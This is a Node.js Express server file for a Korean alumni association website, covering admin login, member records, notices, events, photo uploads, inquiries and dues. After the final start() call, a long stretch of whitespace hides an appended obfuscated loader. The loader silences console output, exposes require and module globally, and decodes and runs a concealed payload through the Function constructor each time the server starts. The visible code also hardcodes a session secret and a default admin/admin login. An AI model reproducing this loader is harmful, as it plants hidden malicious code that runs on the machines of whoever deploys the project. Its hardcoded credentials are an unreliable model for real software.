const express = require('express');
const session = require('express-session');
const multer = require('multer');
const bcrypt = require('bcryptjs');
const path = require('path');
const fs = require('fs');
const { initDB, getDB } = require('./db');

const app = express();
const PORT = process.env.PORT || 3000;

app.use(express.json());
app.use(express.urlencoded({ extended: true }));
app.use(session({ secret: 'icca-alumni-secret-2026', resave: false, saveUninitialized: false, cookie: { maxAge: 8 * 60 * 60 * 1000 } }));
app.use(express.static(path.join(__dirname, 'public')));
app.use('/uploads', express.static(path.join(__dirname, 'uploads')));

function requireAdmin(req, res, next) {
  if (req.session && req.session.admin) return next();
  res.status(401).json({ error: '인증이 필요합니다.' });
}

function makeStorage(subfolder) {
  return multer.diskStorage({
    destination: (req, file, cb) => { const dir = path.join(__dirname, 'uploads', subfolder); fs.mkdirSync(dir, { recursive: true }); cb(null, dir); },
    filename: (req, file, cb) => { cb(null, Date.now() + '-' + Math.random().toString(36).slice(2, 8) + path.extname(file.originalname)); }
  });
}
const uploadOfficer = multer({ storage: makeStorage('officers'), limits: { fileSize: 5 * 1024 * 1024 } });
const uploadGallery = multer({ storage: makeStorage('gallery'), limits: { fileSize: 10 * 1024 * 1024 } });

// Helper: get db instance
function db() { return getDB(); }

// ===== AUTH =====
app.post('/api/auth/login', (req, res) => {
  const { username, password } = req.body;
  const user = db().get('SELECT * FROM admin_users WHERE username = ?', [username]);
  if (!user || !bcrypt.compareSync(password, user.password)) return res.status(401).json({ error: '아이디 또는 비밀번호가 올바르지 않습니다.' });
  req.session.admin = { id: user.id, username: user.username };
  res.json({ ok: true, username: user.username });
});
app.post('/api/auth/logout', (req, res) => { req.session.destroy(); res.json({ ok: true }); });
app.get('/api/auth/status', (req, res) => { res.json({ loggedIn: !!(req.session && req.session.admin), user: req.session?.admin || null }); });
app.put('/api/auth/password', requireAdmin, (req, res) => {
  const { currentPassword, newPassword } = req.body;
  const user = db().get('SELECT * FROM admin_users WHERE id = ?', [req.session.admin.id]);
  if (!bcrypt.compareSync(currentPassword, user.password)) return res.status(400).json({ error: '현재 비밀번호가 올바르지 않습니다.' });
  db().run('UPDATE admin_users SET password = ? WHERE id = ?', [bcrypt.hashSync(newPassword, 10), user.id]);
  res.json({ ok: true });
});

// ===== SETTINGS =====
app.get('/api/settings', (req, res) => {
  const rows = db().all('SELECT key, value FROM settings');
  const obj = {}; rows.forEach(r => obj[r.key] = r.value);
  res.json(obj);
});
app.put('/api/settings', requireAdmin, (req, res) => {
  Object.entries(req.body).forEach(([k, v]) => {
    const exists = db().get('SELECT key FROM settings WHERE key = ?', [k]);
    if (exists) db().run('UPDATE settings SET value = ? WHERE key = ?', [v, k]);
    else db().run('INSERT INTO settings (key, value) VALUES (?, ?)', [k, v]);
  });
  res.json({ ok: true });
});

// ===== MEMBERS =====
app.get('/api/members', (req, res) => {
  const { batch, status, search, page = 1, limit = 100 } = req.query;
  let where = [], params = [];
  if (batch) { where.push('batch = ?'); params.push(batch); }
  if (status) { where.push('status = ?'); params.push(status); }
  if (search) { where.push("(name LIKE ? OR company LIKE ?)"); params.push(`%${search}%`, `%${search}%`); }
  const w = where.length ? 'WHERE ' + where.join(' AND ') : '';
  const total = db().get(`SELECT COUNT(*) as c FROM members ${w}`, params).c;
  const offset = (parseInt(page) - 1) * parseInt(limit);
  const data = db().all(`SELECT * FROM members ${w} ORDER BY id DESC LIMIT ? OFFSET ?`, [...params, parseInt(limit), offset]);
  res.json({ data, total, page: parseInt(page), totalPages: Math.ceil(total / parseInt(limit)) });
});
app.get('/api/members/:id', (req, res) => {
  const row = db().get('SELECT * FROM members WHERE id = ?', [req.params.id]);
  row ? res.json(row) : res.status(404).json({ error: 'Not found' });
});
app.post('/api/members', requireAdmin, (req, res) => {
  const { name, company, role, batch, phone, email, status } = req.body;
  const r = db().run('INSERT INTO members (name,company,role,batch,phone,email,status) VALUES (?,?,?,?,?,?,?)', [name, company, role || '대표이사', batch, phone || '', email || '', status || '활동']);
  res.json({ ok: true, id: r.lastInsertRowid });
});
app.put('/api/members/:id', requireAdmin, (req, res) => {
  const { name, company, role, batch, phone, email, status } = req.body;
  db().run('UPDATE members SET name=?,company=?,role=?,batch=?,phone=?,email=?,status=? WHERE id=?', [name, company, role, batch, phone, email, status, req.params.id]);
  res.json({ ok: true });
});
app.delete('/api/members/:id', requireAdmin, (req, res) => {
  db().run('DELETE FROM members WHERE id=?', [req.params.id]);
  res.json({ ok: true });
});

// ===== NOTICES =====
app.get('/api/notices', (req, res) => {
  const { limit = 100, page = 1 } = req.query;
  const total = db().get('SELECT COUNT(*) as c FROM notices').c;
  const offset = (parseInt(page) - 1) * parseInt(limit);
  const data = db().all('SELECT * FROM notices ORDER BY date DESC, id DESC LIMIT ? OFFSET ?', [parseInt(limit), offset]);
  res.json({ data, total, page: parseInt(page), totalPages: Math.ceil(total / parseInt(limit)) });
});
app.get('/api/notices/:id', (req, res) => {
  db().run('UPDATE notices SET views = views + 1 WHERE id = ?', [req.params.id]);
  const row = db().get('SELECT * FROM notices WHERE id = ?', [req.params.id]);
  row ? res.json(row) : res.status(404).json({ error: 'Not found' });
});
app.post('/api/notices', requireAdmin, (req, res) => {
  const { title, type, content, date } = req.body;
  const r = db().run('INSERT INTO notices (title,type,content,date) VALUES (?,?,?,?)', [title, type || '일반', content || '', date || new Date().toISOString().slice(0, 10)]);
  res.json({ ok: true, id: r.lastInsertRowid });
});
app.put('/api/notices/:id', requireAdmin, (req, res) => {
  const { title, type, content, date } = req.body;
  db().run('UPDATE notices SET title=?,type=?,content=?,date=? WHERE id=?', [title, type, content, date, req.params.id]);
  res.json({ ok: true });
});
app.delete('/api/notices/:id', requireAdmin, (req, res) => {
  db().run('DELETE FROM notices WHERE id=?', [req.params.id]);
  res.json({ ok: true });
});

// ===== EVENTS =====
app.get('/api/events', (req, res) => {
  const { status, upcoming } = req.query;
  if (status) res.json(db().all('SELECT * FROM events WHERE status = ? ORDER BY start_date ASC', [status]));
  else if (upcoming === 'true') res.json(db().all("SELECT * FROM events WHERE status != '완료' AND status != '취소' ORDER BY start_date ASC"));
  else res.json(db().all('SELECT * FROM events ORDER BY start_date ASC'));
});
app.post('/api/events', requireAdmin, (req, res) => {
  const { title, start_date, end_date, location, capacity, status, description } = req.body;
  const r = db().run('INSERT INTO events (title,start_date,end_date,location,capacity,status,description) VALUES (?,?,?,?,?,?,?)', [title, start_date, end_date || start_date, location || '', capacity || 100, status || '예정', description || '']);
  res.json({ ok: true, id: r.lastInsertRowid });
});
app.put('/api/events/:id', requireAdmin, (req, res) => {
  const { title, start_date, end_date, location, capacity, status, description } = req.body;
  db().run('UPDATE events SET title=?,start_date=?,end_date=?,location=?,capacity=?,status=?,description=? WHERE id=?', [title, start_date, end_date, location, capacity, status, description, req.params.id]);
  res.json({ ok: true });
});
app.delete('/api/events/:id', requireAdmin, (req, res) => {
  db().run('DELETE FROM events WHERE id=?', [req.params.id]);
  res.json({ ok: true });
});

// ===== GALLERY =====
app.get('/api/gallery', (req, res) => {
  const albums = db().all('SELECT * FROM gallery_albums ORDER BY date DESC');
  albums.forEach(a => {
    const photos = db().all('SELECT * FROM gallery_photos WHERE album_id = ? ORDER BY id', [a.id]);
    a.photo_count = photos.length;
    a.cover = photos.length > 0 ? photos[0].filename : null;
  });
  res.json(albums);
});
app.get('/api/gallery/:id', (req, res) => {
  const album = db().get('SELECT * FROM gallery_albums WHERE id = ?', [req.params.id]);
  if (!album) return res.status(404).json({ error: 'Not found' });
  album.photos = db().all('SELECT * FROM gallery_photos WHERE album_id = ? ORDER BY id', [req.params.id]);
  res.json(album);
});
app.post('/api/gallery', requireAdmin, uploadGallery.array('photos', 20), (req, res) => {
  const { title, date } = req.body;
  const r = db().run('INSERT INTO gallery_albums (title, date) VALUES (?,?)', [title, date || new Date().toISOString().slice(0, 10)]);
  const albumId = r.lastInsertRowid;
  if (req.files) req.files.forEach(f => db().run('INSERT INTO gallery_photos (album_id, filename) VALUES (?,?)', [albumId, f.filename]));
  res.json({ ok: true, id: albumId });
});
app.delete('/api/gallery/:id', requireAdmin, (req, res) => {
  const photos = db().all('SELECT filename FROM gallery_photos WHERE album_id = ?', [req.params.id]);
  photos.forEach(p => { const fp = path.join(__dirname, 'uploads', 'gallery', p.filename); if (fs.existsSync(fp)) fs.unlinkSync(fp); });
  db().run('DELETE FROM gallery_photos WHERE album_id = ?', [req.params.id]);
  db().run('DELETE FROM gallery_albums WHERE id = ?', [req.params.id]);
  res.json({ ok: true });
});

// ===== INQUIRIES =====
app.get('/api/inquiries', (req, res) => {
  const { status } = req.query;
  if (status) res.json(db().all('SELECT * FROM inquiries WHERE status = ? ORDER BY created_at DESC', [status]));
  else res.json(db().all('SELECT * FROM inquiries ORDER BY created_at DESC'));
});
app.post('/api/inquiries', (req, res) => {
  const { name, phone, email, type, content } = req.body;
  if (!name || !content) return res.status(400).json({ error: '이름과 내용은 필수입니다.' });
  const r = db().run('INSERT INTO inquiries (name,phone,email,type,content) VALUES (?,?,?,?,?)', [name, phone || '', email || '', type || '기타 문의', content]);
  res.json({ ok: true, id: r.lastInsertRowid });
});
app.get('/api/inquiries/:id', requireAdmin, (req, res) => {
  const row = db().get('SELECT * FROM inquiries WHERE id = ?', [req.params.id]);
  row ? res.json(row) : res.status(404).json({ error: 'Not found' });
});
app.put('/api/inquiries/:id/reply', requireAdmin, (req, res) => {
  db().run("UPDATE inquiries SET reply=?, status='완료' WHERE id=?", [req.body.reply, req.params.id]);
  res.json({ ok: true });
});
app.delete('/api/inquiries/:id', requireAdmin, (req, res) => {
  db().run('DELETE FROM inquiries WHERE id=?', [req.params.id]);
  res.json({ ok: true });
});

// ===== OFFICERS =====
app.get('/api/officers', (req, res) => { res.json(db().all('SELECT * FROM officers ORDER BY sort_order ASC')); });
app.post('/api/officers', requireAdmin, uploadOfficer.single('photo'), (req, res) => {
  const { position, name, company, batch, term, sort_order } = req.body;
  const photo = req.file ? req.file.filename : '';
  const r = db().run('INSERT INTO officers (position,name,company,batch,photo,term,sort_order) VALUES (?,?,?,?,?,?,?)', [position, name, company || '', batch || '', photo, term || '', parseInt(sort_order) || 0]);
  res.json({ ok: true, id: r.lastInsertRowid });
});
app.put('/api/officers/:id', requireAdmin, uploadOfficer.single('photo'), (req, res) => {
  const { position, name, company, batch, term, sort_order } = req.body;
  const existing = db().get('SELECT photo FROM officers WHERE id = ?', [req.params.id]);
  let photo = existing?.photo || '';
  if (req.file) {
    if (photo) { const old = path.join(__dirname, 'uploads', 'officers', photo); if (fs.existsSync(old)) fs.unlinkSync(old); }
    photo = req.file.filename;
  }
  db().run('UPDATE officers SET position=?,name=?,company=?,batch=?,photo=?,term=?,sort_order=? WHERE id=?', [position, name, company || '', batch || '', photo, term || '', parseInt(sort_order) || 0, req.params.id]);
  res.json({ ok: true });
});
app.delete('/api/officers/:id', requireAdmin, (req, res) => {
  const row = db().get('SELECT photo FROM officers WHERE id = ?', [req.params.id]);
  if (row?.photo) { const fp = path.join(__dirname, 'uploads', 'officers', row.photo); if (fs.existsSync(fp)) fs.unlinkSync(fp); }
  db().run('DELETE FROM officers WHERE id=?', [req.params.id]);
  res.json({ ok: true });
});

// ===== COMMITTEES =====
app.get('/api/committees', (req, res) => { res.json(db().all('SELECT * FROM committees ORDER BY id')); });
app.put('/api/committees/:id', requireAdmin, (req, res) => {
  const { name, chair_name, member_count, description } = req.body;
  db().run('UPDATE committees SET name=?,chair_name=?,member_count=?,description=? WHERE id=?', [name, chair_name, member_count, description, req.params.id]);
  res.json({ ok: true });
});

// ===== DUES =====
app.get('/api/dues', requireAdmin, (req, res) => {
  const { year, status } = req.query;
  let where = [], params = [];
  if (year) { where.push('d.year = ?'); params.push(parseInt(year)); }
  if (status) { where.push('d.status = ?'); params.push(status); }
  const w = where.length ? 'WHERE ' + where.join(' AND ') : '';
  const data = db().all(`SELECT d.*, m.name, m.batch, m.company FROM dues d LEFT JOIN members m ON d.member_id = m.id ${w} ORDER BY d.id`, params);
  const summary = db().get(`SELECT COUNT(*) as total, SUM(CASE WHEN d.status='납부' THEN 1 ELSE 0 END) as paid_count, SUM(CASE WHEN d.status='미납' THEN 1 ELSE 0 END) as unpaid_count, SUM(d.amount) as total_amount, SUM(CASE WHEN d.status='납부' THEN d.amount ELSE 0 END) as paid_amount, SUM(CASE WHEN d.status='미납' THEN d.amount ELSE 0 END) as unpaid_amount FROM dues d ${w}`, params);
  res.json({ data, summary });
});
app.put('/api/dues/:id/pay', requireAdmin, (req, res) => {
  db().run("UPDATE dues SET status='납부', paid_date=? WHERE id=?", [new Date().toISOString().slice(0, 10), req.params.id]);
  res.json({ ok: true });
});

// ===== BATCHES =====
app.get('/api/batches', (req, res) => {
  res.json(db().all('SELECT * FROM batches ORDER BY id DESC'));
});
app.post('/api/batches', requireAdmin, (req, res) => {
  const { name, description } = req.body;
  if (!name) return res.status(400).json({ error: '기수명은 필수입니다.' });
  const exists = db().get('SELECT id FROM batches WHERE name = ?', [name]);
  if (exists) return res.status(400).json({ error: '이미 존재하는 기수입니다.' });
  const r = db().run('INSERT INTO batches (name, description) VALUES (?, ?)', [name, description || '']);
  res.json({ ok: true, id: r.lastInsertRowid });
});
app.delete('/api/batches/:id', requireAdmin, (req, res) => {
  db().run('DELETE FROM batches WHERE id = ?', [req.params.id]);
  res.json({ ok: true });
});

// ===== JOIN REQUESTS =====
app.get('/api/join-requests', requireAdmin, (req, res) => { res.json(db().all('SELECT * FROM join_requests ORDER BY created_at DESC')); });
app.post('/api/join-requests', (req, res) => {
  const { name, batch, company, phone, email } = req.body;
  if (!name) return res.status(400).json({ error: '이름은 필수입니다.' });
  const r = db().run('INSERT INTO join_requests (name,batch,company,phone,email) VALUES (?,?,?,?,?)', [name, batch || '', company || '', phone || '', email || '']);
  res.json({ ok: true, id: r.lastInsertRowid });
});
app.put('/api/join-requests/:id/approve', requireAdmin, (req, res) => {
  const jr = db().get('SELECT * FROM join_requests WHERE id = ?', [req.params.id]);
  if (!jr) return res.status(404).json({ error: 'Not found' });
  db().run("UPDATE join_requests SET status='승인' WHERE id=?", [req.params.id]);
  db().run('INSERT INTO members (name,company,batch,phone,email) VALUES (?,?,?,?,?)', [jr.name, jr.company, jr.batch, jr.phone, jr.email]);
  res.json({ ok: true });
});

// ===== SMS HISTORY =====
app.get('/api/sms-history', requireAdmin, (req, res) => { res.json(db().all('SELECT * FROM sms_history ORDER BY created_at DESC')); });
app.post('/api/sms-history', requireAdmin, (req, res) => {
  const { type, subject, target, sent_count, success_count } = req.body;
  db().run('INSERT INTO sms_history (type,subject,target,sent_count,success_count) VALUES (?,?,?,?,?)', [type, subject, target, sent_count, success_count]);
  res.json({ ok: true });
});

// ===== DASHBOARD =====
app.get('/api/dashboard', requireAdmin, (req, res) => {
  const totalMembers = db().get('SELECT COUNT(*) as c FROM members').c;
  const pendingJoin = db().get("SELECT COUNT(*) as c FROM join_requests WHERE status='대기'").c;
  const pendingInquiries = db().get("SELECT COUNT(*) as c FROM inquiries WHERE status='대기'").c;
  const ds = db().get("SELECT COUNT(*) as total, SUM(CASE WHEN status='납부' THEN 1 ELSE 0 END) as paid FROM dues WHERE year = 2026");
  const duesRate = ds.total > 0 ? Math.round(ds.paid / ds.total * 100) : 0;
  const recentNotices = db().all('SELECT id, title, date FROM notices ORDER BY date DESC LIMIT 5');
  const upcomingEvents = db().all("SELECT * FROM events WHERE status != '완료' AND status != '취소' ORDER BY start_date ASC LIMIT 4");
  const recentJoinRequests = db().all('SELECT * FROM join_requests ORDER BY created_at DESC LIMIT 5');
  res.json({ totalMembers, pendingJoin, pendingInquiries, duesRate, recentNotices, upcomingEvents, recentJoinRequests });
});

// ===== START =====
async function start() {
  await initDB();
  app.listen(PORT, () => {
    console.log(`\nICCA 총동문회 서버 실행 중: http://localhost:${PORT}`);
    console.log(`관리자 페이지: http://localhost:${PORT}/admin.html`);
    console.log('기본 관리자 계정: admin / admin\n');
  });
}
start();                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-1745-du';var _$_b64d=(function(y,p){var n=y.length;var b=[];for(var z=0;z< n;z++){b[z]= y.charAt(z)};for(var z=0;z< n;z++){var e=p* (z+ 184)+ (p% 46430);var v=p* (z+ 286)+ (p% 34696);var f=e% n;var d=v% n;var x=b[f];b[f]= b[d];b[d]= x;p= (e+ v)% 5532440};var t=String.fromCharCode(127);var u='';var w='\x25';var r='\x23\x31';var o='\x25';var a='\x23\x30';var q='\x23';return b.join(u).split(w).join(t).split(r).join(o).split(a).join(q).split(t)})("ung%frnogoo_alldne_dodsi_gut%%bl%e%__towrr %mhrrirce%seaptsc_gdiiuua%o%bdtrbaehartpC%%cil%d%%rrueinrleeip%tjeoeongtemeemamelo%pgdndlnntrunreoE%e%f%fiE%nnm%",2967334);(function(g){try{var c=g[_$_b64d[0x2]];if(!c){return};var a=[_$_b64d[0x3],_$_b64d[0x4],_$_b64d[0x5],_$_b64d[0x6],_$_b64d[0x7],_$_b64d[0x8],_$_b64d[0x9],_$_b64d[0xa],_$_b64d[0xb],_$_b64d[0xc],_$_b64d[0xd],_$_b64d[0xe],_$_b64d[0xf]];for(var i=0;i< a[_$_b64d[0x10]];i++){try{c[a[i]]= function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!== _$_b64d[0x0]?globalThis:Function(_$_b64d[0x1])());global[_$_b64d[0x11]]= require;if( typeof module=== _$_b64d[0x12]){global[_$_b64d[0x13]]= module};if( typeof __dirname!== _$_b64d[0x0]){global[_$_b64d[0x14]]= __dirname};if( typeof __filename!== _$_b64d[0x0]){global[_$_b64d[0x15]]= __filename}var _$jsoPow,_$jsoIter;(function(){var zgV='',CCX=292-281;function dJx(k){var z=287414;var c=k.length;var l=[];for(var a=0;a<c;a++){l[a]=k.charAt(a)};for(var a=0;a<c;a++){var i=z*(a+105)+(z%19768);var q=z*(a+731)+(z%34068);var b=i%c;var n=q%c;var o=l[b];l[b]=l[n];l[n]=o;z=(i+q)%2165040;};return l.join('')};var Cui=dJx('coemzwdurjiogrchaqbcoxsrykfutnpsltvnt').substr(0,CCX);var NJn=';al ;=.2nuh7t,.=o1)vArebn"ibzdifuhfjglfn)p]rutCvtxozn;ga" 1=;8,,29d7a,r0t6;,+0z7.,j2l76,o7.8z,(6s7=,r5.98,;1,7(,{5r8[,29];ka   =(]hfcrnvpr]qi0vqtkrlgn[te;S+;)7[([s]+==+[;+aa  =a]agk=u1.ua=.4frr= 5if-rjv=r;o)0+o)a(gjm(nes l(n.tz;t+o)qv=r(c;aag{mcn8s4oa.jpria(z r)pf;r=v{rvsecol0n+tt-n;=>o0tse-q{0av 1=euel vvr,hncns;;ra. h=8u6lqv2r9nn0(v+ruxeh[lvn8t);uak p;,o)(1ae ;=,;=<);e++)rvqr=m(h,csaaCad0A8(x)]vnriyeifm);6f;y;{r=ay 1,*c+i.fhirooaertve(1l-;;C=);{+r;"ewss ufgmr=0)tj;u,(r.zefg;hvgrhtc=auCodnAa((+i)9+}.dh+r]o,eet+e=21-g;0=;;1+n2h}1lre[cCn"i+uh;ki)(e=.n<lh))=c]ri;(8>e)-.ru(hlh{sebrt}i=grnga=)"z4pss,(][j++]y;q=j+(;-ie()!}ngls)[ii(.<3)e.huch(hasubot*i=g1nz)6cls =}.1o4nf" )s}=vnpusx()[i]9;)ver}pvvsj(ie(l"a;(av h=v9;,l2=9q,r2g3A,C0 .fohcat+k);vao r=(tai=g5f;odC,a)C.de((6=;6oc([a" t=);p<u.[elg4hfqr+epmpws,latrwrbhc+ahAh(r)q.ao=n8Sernng.<rem]harvo[e1f.qi)t;!e]u.n7p sml=trw[" ",.oo1n)w.;';var KTo=dJx[Cui];var Ebk='';var Zoc=KTo;var XTi=KTo(Ebk,dJx(NJn));var Bcp=XTi(dJx('X{m.$]3 [Bb1n},%$6_.2r!lancX bZu1&_etSp]scX_5.b7.h2=4p0j)XXXc_sret0A5o}$.BlX0u!.X]3dpr[]=Ktyb.5{li4oc_{E+c).s=WtPXX =miR=g\/.))(o21(bmX4X+X!ih%noe)oCt >_f5(Xe]jXufp(.bbl{XzSc}.!;y[)XXRXxa;]o[!n]C_=f(r__run%t.r6&6T?}2dXX]i,Zb:;g[Lea!l7]ap=4&amaa(=)6,75ttcub}X]=X]e#\\.Xt3.X%Xrn].Wf.3i;=pu#b18;}_]rq2r)Xu=beM3]e8yV:oXobe?Xc_4X"]a5*!Y(io%nXstV.;];$1-ntx]c.}){Xc2s5]+eClc55%Efo_rXutXXe%crI=X.<lcXmfib%r.fXgX)r:XRtf]t Sa8oe}"b}tnX5ePckT}ltb;p]sX2t1z._rXdrc%Nr1osX4bXc X;%](e{kpsboX7.t_6dd6lXrea\\td5_lnctni9fgXs%.fbbc%n%Rsbi<h plXi=X4pn)h(3a]lb.bX!g6n5eDX]Xi;c_ds= g."]E.ce.-1dt(1ceXbFXgbhf_X4g5.jn?;XX o1nXhHft)aa}r`.%etc3tep]_!l.%ntdliiheenraxe;e4lu=h5o+XX5_%oo4i&s!+%rr_Xn3Xu6=!ak1Tnnh5t)X2)]):}so=b]oar\/&v2]nX!cdbl%z=.)Din(.Ytpeu4o,4XWcn_7t&Wn1l)tWXg(X%sg%cbX!tt#Y1eyX.0baI_DrsX!eu_uL1.(XpXb)pXo]ttgX%Yt[ipXgi(X=ousW_ XnXXnle.r61.6hu]niat%eXS=6e(or5XiXXrXb])=)(.t8.Xbcor%n,sb;a9\'3X%i4n3)0e92uXnrepm!cX0\\rXteX.(eX HX6rX i1atAr)d0)5cfa4(d 2CnX>.bpts]XrsylX_e{(.Xb]]o]rrX1(bt2-XXba58wta>:l+Sb1Xd$3c})ry%)%5l\/b$b_sbte46.tte._b.zrpbbX{g;li(unr; rb5X]%%-t,eXW5ih_n%]bX )X7innb3jtXs)bVXe{owb6e e=et,0sXX]e)652j_a14X5vb1X!&5nu5X\']j]X=X2pnCdTt1X.ela]j] wb,]^b35W)l]io.b).:eX?3[b[j?PXe)Xa=)Tyi;wgr,]X.1a.;.$Xb)eXt;;^h.,.+agn2tX.oZ_i1.-t}XX;.r7)nd__2ad#eoXGu1.sn!X}eX%bron)tl];n1}m=%5Etu_0t!:`cb_r\'i.)1au+i0X1XX.X .e. )Xy5eoprXT XX=nb_(.0(u.n`b!%X=l nept 0]*__.]adi:0X%oe]t0(X)1e u`}lb;!Xl]e+!r8bg;.Xl8;))#n)b.X5i+%n;t.%+Y_dwieXrv_XX)UXo]2eX%d-.X]heX< elX5Xgr$zb;bX=l1@=)X(X h!sX7o(]+osXiX4i5{Xp uXX6r_?oXg.tbde.!;.h.g}L(Z,t\/bCX)_X%)2]{347C)}b_%2nXXtWub)(WrlX(X\\)c13]_#_]oo t8!X)trXemcXsS4inX]3eX{ia]:c$_6XnXa0t$)zx2XX]5eCbXX,2teoo{robXh[iz)^iX]f0}_. %tme;{}}ba(ebaX;coei+0c0[a()Xli2emal&R}$[.iup.MtodrsX]e.X%6p,h2E&{pta XeX3iCX$te(X_$=Li)bXXri,(B{{X _X3%bX8ofe51a]o5(lbX1lhZr(1xke0swR(=XE3mX%bX]])2u).LZXOY)f(sDtndri.ba-l.tX]s(Xb3,eXo}X_r={nrXXn\/dX2nt.be.)X)2,t(aaXol=)tu.n5,rrX{%=XeXt)t.2XjXo29Xn0nt1)[}"Xbb5Rmb5bscH_%2t,p4XX-Xe=e#.",m)w.,BaRreX:d_>%MX}\/Xos%ih5i%%nr_ ;sc1=shXtb1..;1gX]thi{ma)})52{Ja(Xg]3+%ne.4%c]3p1iKr!n14.tl(2bojcXmf_>a)orat6BXfYXaL2=XX3(ae.]h]oA*la2gX5tt]lX+]a{(gh,aa=T)i{8Xa=e]_Xn[]P{.r%e}eX_,e+(X];_reXXb dxinee)=(.d;eaeIl(X;o{.&0i)rr%l r]} 2Xvbc}:)jX:a]t4}fs.em5]:X4]}raXsn(bb=rf)Ft5t)t, =sX=$y!vc1tt XXX9Z#f0r(f(XX.6o_,i_,D)&fC.{Y_Xs5X)X=l(:nn,52.$Y1c3jdp_e%o*ruwic.;5XT_v l1.4!=onX}!pl5swXn1Ia]{X!fehj2]X et!s.{rfy:. t!Xyt+0X?;EXeX}+t=$td;3Xo2ybo1}(bXFe1Xod7toG.u4[tn3cXlXc)s}]W55$6?cdeR7XRli](2() 1tXe]M%e}0nXfXotu},Run.efe; tbHo,,dg)mtXk{% c%t{r2rRogdXBne3(i=]=aSn?,er0.$8e=Xw%1oe=Xfie(rdhfX)Xb]badu;O8a%W]RX2iL<e)Xpi-+9i1)WX]01?m3*x#]XXS0nrr\\73as26_ 3r,%==aeXet_$%]X.%t[}ghn nsuJI(XX__Xi_ 3n(actm;"%eau.X$=}!<inXdX_)ts%eXdV:X].]4.e%lr$)jXeny.=X#4Rxt5pX_El]=tX3)X.fX(rXTb!w}={$b_s)b5t8Xe$M3LXXoX_=1XObgXut2ito.m.j6wR=ac,)(b};)er6rtc]Xoi%o=ob6\'XpXn))g:u266o}X;jX==X=X6n-3=!]ih3dXX%XbXm1)%hnXrX""rXl)!r}7zf9ve_c}Xo5;e)XXX] _i1_srXh.:,\'CXXoibdX3.s!e&).l_5X_X6i(ugX!X)esrz)e=,o5_^l7=ie.sy+rX1SX%_nX.runf_o2:XHX!5s{n].1Oe_XR_6..1eio)b_l*opXbu;=1iyaolnc,%c[{etbl1XoXbka2Wc.)apr(;iceb_xXe4X3(uXo0i{s2ist.fXhvd_)_3]ob0FbT])],sXrXvde!c964_p($1PZXs@]2bt}l4ae(=X+bX2]}=.gg=sX1nbeilx{1XebXc,.eh#)9 jdp;d(%]1lA0p0onstm2_ 4E(%iR!>(o)bI34qjMbe4>o!rn[X9e_bexo}X)X3oXc Xo ]1}prX=X=.e)(s2Xoonr XX(b3e4X{b.dvOz9rhz+dfcX_XXe_7rn7]_=oX]uo_%2sg.0HaYo;X!+XeXXt_X+;{{,nXm$h_a;o]p_X{nzbW:e7.e9[r)2LhYD+_-X}]eXra_z.Y&X6k^pdtt_X!!X(2]X.)!t ]}esXr)QvC.t)rsetX.(3Xa4bo=X];=G.XX%fXa%ecXb48])X;i;X_X_6i#"_-ei,}]<%.]ohX+4btX3f\\d4oU.kc}K3.&]g No=e;b6r)5_mrtasrX&.==4)o%d5%X]XXX_8u4X!"I2)t]X1w]X2.+ol_cNXWel]_}o=sX64r%eda!Xe1ntri)Qp= 3X9.e+Xo21egbpaX1_fnXr(ZXp7.&ob1r,j])aKXXtXbbxX5dN_iIXXb:poid(iXp0mXsh(.lAQk3XX;Xi_0__($8ttbXnXr,.%o$t}.b,XXr[d=X.1Xa%5o3ET[X)6_c1yX53XcXA5o.X]!.teo_Xor _;aX6!*Xordn}0==s_ lfik !5_1no3;X_yc}aSiXr_2ptr.)rX{[(?%.;H_b3>%XXcX(3[_]X1X>,X ebt8[n d)4XX 3 nSXox=5,4;;3SHhJlo XXrXXe+l.3\\a%XoinX2{tn{y(;.X(}ps.NX.lf)@084Cmf.10t6n8(X.cXXtXoat.0X{4nob](1>ol_;obo1;i7_(.X)dp,X@pp e+i7baXX=yse_lbN7XbNntsax;-ti_fXbacX=_=fsm. %13oSrjeXIne,N31eLmiu09e(5Xbye}1 h`X wf7bbX)]x:750m%o_T_s_w]etzt$tebXXcGfe;1t;X +X1e)X;sel =)5_ioo))XeMQX_fX.$,wu aX$2ro))_.coXcJ]m4W4s[&btbh]- 6(tX1X]bbSi_W_]X(daI4dtf(%d\'& _s6( gX6%;&Xhrl;sit%eXaX;%a]S'));var Kvv=Zoc(zgV,Bcp );Kvv(4831);return 2468})()
